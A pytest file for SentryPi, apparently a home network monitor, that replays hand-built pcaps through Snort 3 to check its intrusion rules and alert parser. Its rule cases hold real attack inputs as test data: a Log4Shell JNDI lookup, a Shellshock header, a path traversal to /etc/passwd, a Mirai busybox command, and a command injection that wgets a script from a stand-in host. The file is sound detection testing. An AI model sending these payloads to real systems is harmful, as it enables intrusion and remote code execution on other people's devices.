"""Snort 3 end to end: the real Snort binary, SentryPi's Snort config and rules, the adapter.

Snort reads a small pcap built here (a home device opening Telnet to the internet, and a
DNS lookup of a .onion name), writes ``alert_json.txt`` with the fields chosen in
``config/snort/sentrypi.lua``, and the adapter must turn each line into the expected
alert. This is the check that the config, the rules and the parser agree with each other
and with Snort itself, which fixture-only tests cannot show.

Marked ``snort``, so the default run deselects it, like the ``lab`` and ``pi`` tests.
Run it with ``pytest -m snort`` after ``deploy/snort/build-snort3.sh``.
"""

from __future__ import annotations

import os
import shutil
import struct
import subprocess
from pathlib import Path

import pytest

from sentrypi.core.models import Severity
from sentrypi.services.snort.adapter import SnortAdapter

ROOT = Path(__file__).resolve().parents[2]
SNORT = shutil.which("snort") or ("/usr/local/bin/snort" if Path("/usr/local/bin/snort").exists() else None)
# SENTRYPI_SNORT_ETC names the stock config directory of a Snort built under another
# prefix (CI builds into the home directory).
STOCK_CONFIG_DIRS = [
    Path(p) for p in (os.environ.get("SENTRYPI_SNORT_ETC"), "/usr/local/etc/snort", "/etc/snort") if p
]

pytestmark = [
    pytest.mark.snort,
    pytest.mark.skipif(SNORT is None, reason="Snort 3 is not installed"),
]

PKT_TIME = 1_765_828_801  # 2025-12-15T20:00:01Z


# --------------------------------------------------------------------------- pcap writer
def _checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\0"
    total = sum(struct.unpack(f"!{len(data) // 2}H", data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return ~total & 0xFFFF


def _ip(src: str, dst: str, proto: int, payload: bytes) -> bytes:
    def addr(a: str) -> bytes:
        return bytes(int(x) for x in a.split("."))

    header = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload), 1, 0, 64, proto, 0, addr(src), addr(dst))
    header = header[:10] + struct.pack("!H", _checksum(header)) + header[12:]
    return header + payload


def _l4_checksum(src: str, dst: str, proto: int, segment: bytes) -> int:
    pseudo = bytes(int(x) for x in src.split(".")) + bytes(int(x) for x in dst.split("."))
    pseudo += struct.pack("!BBH", 0, proto, len(segment))
    return _checksum(pseudo + segment)


def tcp_syn(src: str, sport: int, dst: str, dport: int) -> bytes:
    seg = struct.pack("!HHIIBBHHH", sport, dport, 1000, 0, 5 << 4, 0x02, 64240, 0, 0)
    seg = seg[:16] + struct.pack("!H", _l4_checksum(src, dst, 6, seg)) + seg[18:]
    return _ip(src, dst, 6, seg)


def udp_dns_query(src: str, sport: int, dst: str, name: str) -> bytes:
    qname = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\0"
    dns = struct.pack("!HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0) + qname + struct.pack("!HH", 1, 1)
    seg = struct.pack("!HHHH", sport, 53, 8 + len(dns), 0) + dns
    seg = seg[:6] + struct.pack("!H", _l4_checksum(src, dst, 17, seg)) + seg[8:]
    return _ip(src, dst, 17, seg)


def tcp(src: str, sport: int, dst: str, dport: int, flags: int, seq: int = 1000, ack: int = 0,
        payload: bytes = b"") -> bytes:
    seg = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, 5 << 4, flags, 64240, 0, 0) + payload
    seg = seg[:16] + struct.pack("!H", _l4_checksum(src, dst, 6, seg)) + seg[18:]
    return _ip(src, dst, 6, seg)


SYN, ACK, PSH, FIN, URG = 0x02, 0x10, 0x08, 0x01, 0x20


def tcp_session(client: str, cport: int, server: str, sport: int, payload: bytes) -> list[bytes]:
    """A three-way handshake and one data segment, so ``flow:established`` rules see it."""
    return [
        tcp(client, cport, server, sport, SYN, seq=1000),
        tcp(server, sport, client, cport, SYN | ACK, seq=5000, ack=1001),
        tcp(client, cport, server, sport, ACK, seq=1001, ack=5001),
        tcp(client, cport, server, sport, PSH | ACK, seq=1001, ack=5001, payload=payload),
    ]


def udp(src: str, sport: int, dst: str, dport: int, payload: bytes) -> bytes:
    seg = struct.pack("!HHHH", sport, dport, 8 + len(payload), 0) + payload
    seg = seg[:6] + struct.pack("!H", _l4_checksum(src, dst, 17, seg)) + seg[8:]
    return _ip(src, dst, 17, seg)


def icmp_echo(src: str, dst: str, size: int, seq: int = 1) -> bytes:
    msg = struct.pack("!BBHHH", 8, 0, 0, 0x4242, seq) + b"A" * size
    msg = msg[:2] + struct.pack("!H", _checksum(msg)) + msg[4:]
    return _ip(src, dst, 1, msg)


def write_pcap(path: Path, packets: list[bytes], step: float = 1.0) -> None:
    """Packets ``step`` seconds apart; floods use a small step to fit a rule's time window."""
    eth = bytes.fromhex("020000000001" "020000000002" "0800")
    with path.open("wb") as fh:
        fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for i, pkt in enumerate(packets):
            frame = eth + pkt
            usec = 250_000 + round(i * step * 1_000_000)
            fh.write(struct.pack("<IIII", PKT_TIME + usec // 1_000_000, usec % 1_000_000, len(frame), len(frame)))
            fh.write(frame)


# --------------------------------------------------------------------------- test
@pytest.fixture
def snort_conf(tmp_path: Path) -> Path:
    """The stock Snort config files with SentryPi's tweak and rules beside them."""
    stock = next((d for d in STOCK_CONFIG_DIRS if (d / "snort.lua").exists()), None)
    if stock is None:
        pytest.skip("stock snort.lua not found")
    conf = tmp_path / "etc"
    conf.mkdir()
    for path in stock.iterdir():  # snort.lua includes the defaults and file_magic.rules
        if path.is_file() and path.suffix in {".lua", ".rules"}:
            shutil.copy(path, conf / path.name)
    shutil.copy(ROOT / "config" / "snort" / "sentrypi.lua", conf / "sentrypi.lua")
    rules = conf / "rules"
    rules.mkdir()
    shutil.copy(ROOT / "config" / "snort" / "rules" / "sentrypi.rules", rules / "sentrypi.rules")
    return conf


def run_snort(conf: Path, *args: str, env: dict[str, str]) -> subprocess.CompletedProcess[str]:
    assert SNORT is not None
    return subprocess.run(  # noqa: S603 - fixed argv, test only
        [SNORT, "-c", str(conf / "snort.lua"), "--tweaks", "sentrypi", "-k", "none", "-q", *args],
        capture_output=True, text=True, timeout=120, env={**os.environ, **env}, check=False,
    )


def test_config_validates(snort_conf: Path):
    result = run_snort(snort_conf, "-T", env={"SENTRYPI_RULE_DIR": str(snort_conf / "rules")})
    assert result.returncode == 0, result.stdout + result.stderr


def test_snort_alerts_reach_sentrypi(snort_conf: Path, tmp_path: Path):
    pcap = tmp_path / "home.pcap"
    write_pcap(pcap, [
        tcp_syn("192.168.1.50", 51000, "203.0.113.9", 23),       # sid 1000001
        udp_dns_query("192.168.1.51", 40000, "192.168.1.1", "abcdefghijklmnop.onion"),  # 1000003
        tcp_syn("192.168.1.52", 51001, "93.184.216.34", 443),    # nothing
    ])
    logdir = tmp_path / "log"
    logdir.mkdir()
    alert_log = logdir / "alert_json.txt"
    alert_log.touch()

    class S:
        snort_enabled = True
        snort_binary = SNORT
        snort_config = str(snort_conf / "snort.lua")
        snort_alert_log = str(alert_log)
        snort_interface = None

    class P:
        def __init__(self) -> None:
            self.submitted: list = []

        def submit(self, detection, *, now=None):
            self.submitted.append(detection)
            return detection

    pipeline = P()
    adapter = SnortAdapter(S(), pipeline=pipeline)
    assert adapter.start()

    result = run_snort(
        snort_conf, "-r", str(pcap), "-l", str(logdir),
        env={"SENTRYPI_RULE_DIR": str(snort_conf / "rules"), "TZ": "UTC"},
    )
    assert result.returncode == 0, result.stdout + result.stderr

    assert adapter.poll(now=0.0) == 2, alert_log.read_text()
    telnet, onion = sorted((d.alert for d in pipeline.submitted), key=lambda a: a.rule_id or "")

    assert telnet.title == "SENTRYPI Telnet connection attempt from a home device"
    assert telnet.rule_id == "1:1000001"
    assert telnet.severity is Severity.CRITICAL  # classtype attempted-admin, priority 1
    assert telnet.ts == PKT_TIME + 0.25
    assert telnet.evidence["src_ip"] == "192.168.1.50"
    assert telnet.evidence["dst_ip"] == "203.0.113.9"
    assert telnet.evidence["dst_port"] == 23

    assert onion.title == "SENTRYPI DNS lookup of a Tor .onion name"
    assert onion.rule_id == "1:1000003"
    assert onion.severity is Severity.MEDIUM  # rule sets priority:3
    assert onion.ts == PKT_TIME + 1.25
    assert onion.evidence["src_ip"] == "192.168.1.51"


# --------------------------------------------------------------------------- every rule fires
HOME, HOME2, OUT = "192.168.1.20", "192.168.1.30", "198.51.100.7"


def _http(path: str, headers: str = "") -> bytes:
    return f"GET {path} HTTP/1.1\r\nHost: cam\r\n{headers}\r\n".encode()


# sid -> (packets, step between packets). Each is built to trigger exactly that rule.
RULE_CASES: dict[int, tuple[list[bytes], float]] = {
    1000001: ([tcp(HOME, 50001, OUT, 23, SYN)], 1.0),
    1000002: ([tcp(OUT, 50001, HOME, 2323, SYN)], 1.0),
    1000003: ([udp_dns_query(HOME, 40000, "192.168.1.1", "abcdefghijklmnop.onion")], 1.0),
    1000004: (tcp_session(OUT, 50002, HOME, 80, _http("/shell?cmd=cd+/tmp+%26%26+/bin/busybox+MIRAI")), 0.01),
    1000005: ([tcp(HOME, 50003, OUT, 4444, SYN)], 1.0),
    1000006: ([tcp(HOME, 50004, OUT, 9001, SYN)], 1.0),
    1000007: ([icmp_echo(HOME, OUT, 1000, seq=i) for i in range(6)], 0.5),
    1000008: (tcp_session(HOME, 50005, OUT, 3333,
                          b'{"id":1,"method":"mining.subscribe","params":["xmrig/6.21"]}\n'), 0.01),
    1000010: ([tcp(OUT, 40000 + i, HOME, 1000 + i, 0) for i in range(6)], 0.01),
    1000011: ([tcp(OUT, 40000 + i, HOME, 1000 + i, FIN | PSH | URG) for i in range(6)], 0.01),
    1000012: ([tcp(OUT, 40000 + i, HOME, 1000 + i, SYN) for i in range(26)], 0.01),
    1000013: ([tcp(HOME, 40000 + i, HOME2, 1000 + i, SYN) for i in range(41)], 0.01),
    1000020: ([tcp(OUT, 40000 + i, HOME, 22, SYN) for i in range(11)], 0.5),
    1000021: ([tcp(HOME, 40000 + i, OUT, 22, SYN) for i in range(21)], 0.5),
    1000022: (tcp_session(OUT, 50006, HOME, 80, _http("/", "Authorization: Basic YWRtaW46YWRtaW4=\r\n")), 0.01),
    1000023: ([tcp(OUT, 50007, HOME, 3389, SYN)], 1.0),
    1000030: (tcp_session(OUT, 50008, HOME, 8080, _http("/?q=${jndi:ldap://198.51.100.7/a}")), 0.01),
    1000031: (tcp_session(OUT, 50009, HOME, 80, _http("/cgi-bin/status", "User-Agent: () { :; }; /bin/id\r\n")), 0.01),
    1000032: (tcp_session(OUT, 50010, HOME, 80, _http("/cgi-bin/../../../../etc/passwd")), 0.01),
    1000033: (tcp_session(OUT, 50011, HOME, 80, _http("/ping.cgi?ip=1.1.1.1;wget http://198.51.100.7/x.sh")), 0.01),
    1000040: ([tcp(HOME, 50012, OUT, 445, SYN)], 1.0),
    1000041: ([udp(OUT, 50013, HOME, 1900, b"M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n\r\n")], 1.0),
    1000042: (tcp_session(HOME, 50014, OUT, 21, b"PASS hunter2\r\n"), 0.01),
}


def _sids_fired(snort_conf: Path, tmp_path: Path, packets: list[bytes], step: float) -> list[int]:
    import json

    pcap = tmp_path / "case.pcap"
    write_pcap(pcap, packets, step=step)
    logdir = tmp_path / "caselog"
    logdir.mkdir(exist_ok=True)
    result = run_snort(
        snort_conf, "-r", str(pcap), "-l", str(logdir),
        env={"SENTRYPI_RULE_DIR": str(snort_conf / "rules"), "TZ": "UTC"},
    )
    assert result.returncode == 0, result.stdout + result.stderr
    log_file = logdir / "alert_json.txt"
    if not log_file.exists():
        return []
    return [int(json.loads(line)["sid"]) for line in log_file.read_text().splitlines() if line.strip()]


def test_every_sentrypi_rule_has_a_case():
    from sentrypi.services.soc.catalog import parse_snort_rules

    sids = {r.sid for r in parse_snort_rules(ROOT / "config" / "snort" / "rules" / "sentrypi.rules")}
    assert sids == set(RULE_CASES)


@pytest.mark.parametrize("sid", sorted(RULE_CASES))
def test_rule_fires_on_its_attack(snort_conf: Path, tmp_path: Path, sid: int):
    packets, step = RULE_CASES[sid]
    fired = _sids_fired(snort_conf, tmp_path, packets, step)
    assert set(fired) == {sid}, f"expected only {sid}, got {fired}"


def test_normal_home_traffic_fires_nothing(snort_conf: Path, tmp_path: Path):
    packets = [
        *tcp_session(HOME, 50100, "93.184.216.34", 443, b"\x16\x03\x01\x00\x05hello"),
        *tcp_session(HOME, 50101, "93.184.216.34", 80, _http("/index.html")),
        *tcp_session(HOME2, 50102, HOME, 8080, _http("/api/status", "Authorization: Basic dXNlcjpzM2NyZXQ=\r\n")),
        udp_dns_query(HOME, 40001, "192.168.1.1", "time.example.com"),
        udp(HOME, 50103, "239.255.255.250", 1900, b"M-SEARCH * HTTP/1.1\r\n\r\n"),
        icmp_echo(HOME, "93.184.216.34", 56),
        *[tcp(HOME, 41000 + i, "93.184.216.34", 443, SYN) for i in range(10)],
    ]
    assert _sids_fired(snort_conf, tmp_path, packets, 0.05) == []
